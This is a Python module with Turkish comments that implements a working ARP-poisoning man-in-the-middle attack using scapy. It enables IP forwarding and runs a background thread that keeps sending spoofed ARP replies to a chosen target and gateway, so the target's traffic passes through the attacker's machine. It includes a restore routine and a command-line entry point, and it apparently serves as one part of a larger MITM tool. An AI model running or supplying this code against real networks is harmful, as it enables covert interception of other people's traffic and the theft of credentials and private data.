from scapy.all import ARP, send, getmacbyip
import threading
import time
import subprocess

class ARPPoison:
    def __init__(self):
        self.stop_event = threading.Event()
        self.thread = None
        self.target_ip = None
        self.gateway_ip = None

    def enable_forwarding(self):
        """IP forwarding'i aktif eder."""
        subprocess.call("echo 1 > /proc/sys/net/ipv4/ip_forward", shell=True)
        print("[+] IP forwarding açıldı")

    def disable_forwarding(self):
        """IP forwarding'i kapatır."""
        subprocess.call("echo 0 > /proc/sys/net/ipv4/ip_forward", shell=True)

    def restore(self, target_ip, gateway_ip):
        """ARP tablosunu eski haline getirir (Yunus'un op=2 ve hwsrc düzeltmesi)."""
        target_mac = getmacbyip(target_ip)
        gateway_mac = getmacbyip(gateway_ip)
        if target_mac and gateway_mac:
            # op=2 is-at cevabıdır. hwsrc eklenerek onarım garantiye alınır.
            packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac)
            send(packet, count=4, verbose=False)

    def _poison_loop(self):
        """Arka planda çalışacak sonsuz döngü (Thread)."""
        target_mac = getmacbyip(self.target_ip)
        gateway_mac = getmacbyip(self.gateway_ip)

        if not target_mac or not gateway_mac:
            print("[!] MAC adresleri bulunamadı. Çıkılıyor.")
            return

        print(f"[+] Hedef: {self.target_ip}")
        print(f"[+] Gateway: {self.gateway_ip}")
        print("[+] ARP zehirleme başladı...\n")
        print("[!] MITM aktif. Durdurmak için CTRL+C...\n")

        # stop_event tetiklenene kadar arka planda sessizce çalışır
        while not self.stop_event.is_set():
            send(ARP(op=2, pdst=self.target_ip, hwdst=target_mac, psrc=self.gateway_ip), verbose=False)
            send(ARP(op=2, pdst=self.gateway_ip, hwdst=gateway_mac, psrc=self.target_ip), verbose=False)
            time.sleep(2)

    def start(self, target_ip, gateway_ip):
        """Main.py tarafından çağrılacak başlatma metodu."""
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        
        self.enable_forwarding()
        self.stop_event.clear()
        
        # Döngüyü ana programı bloklamaması için Thread içine alıyoruz
        self.thread = threading.Thread(target=self._poison_loop)
        self.thread.daemon = True
        self.thread.start()

    def stop(self):
        """Main.py tarafından çağrılacak durdurma ve onarma metodu."""
        print("\n[!] MITM durduruluyor, ağ onarılıyor...")
        
        self.stop_event.set() # Thread döngüsünü kırar
        if self.thread:
            self.thread.join() # Thread'in tamamen kapanmasını bekler
            
        if self.target_ip and self.gateway_ip:
            self.restore(self.target_ip, self.gateway_ip)
            print(f"[+] Onarıldı: {self.target_ip} <- {self.gateway_ip}")
            self.restore(self.gateway_ip, self.target_ip)
            
        self.disable_forwarding()
        print("[+] MITM durduruldu, ağ eski haline döndü.")

# Sadece bu dosya test edilmek istenirse çalışacak blok (Main.py'yi etkilemez)
if __name__ == "__main__":
    import sys
    if len(sys.argv) != 3:
        print("Kullanım: sudo python3 arp_poison.py <hedef_ip> <gateway_ip>")
        sys.exit(1)
        
    mitm = ARPPoison()
    try:
        mitm.start(sys.argv[1], sys.argv[2])
        # Thread arkada çalışırken ana programın kapanmaması için boş bir döngü
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        mitm.stop()
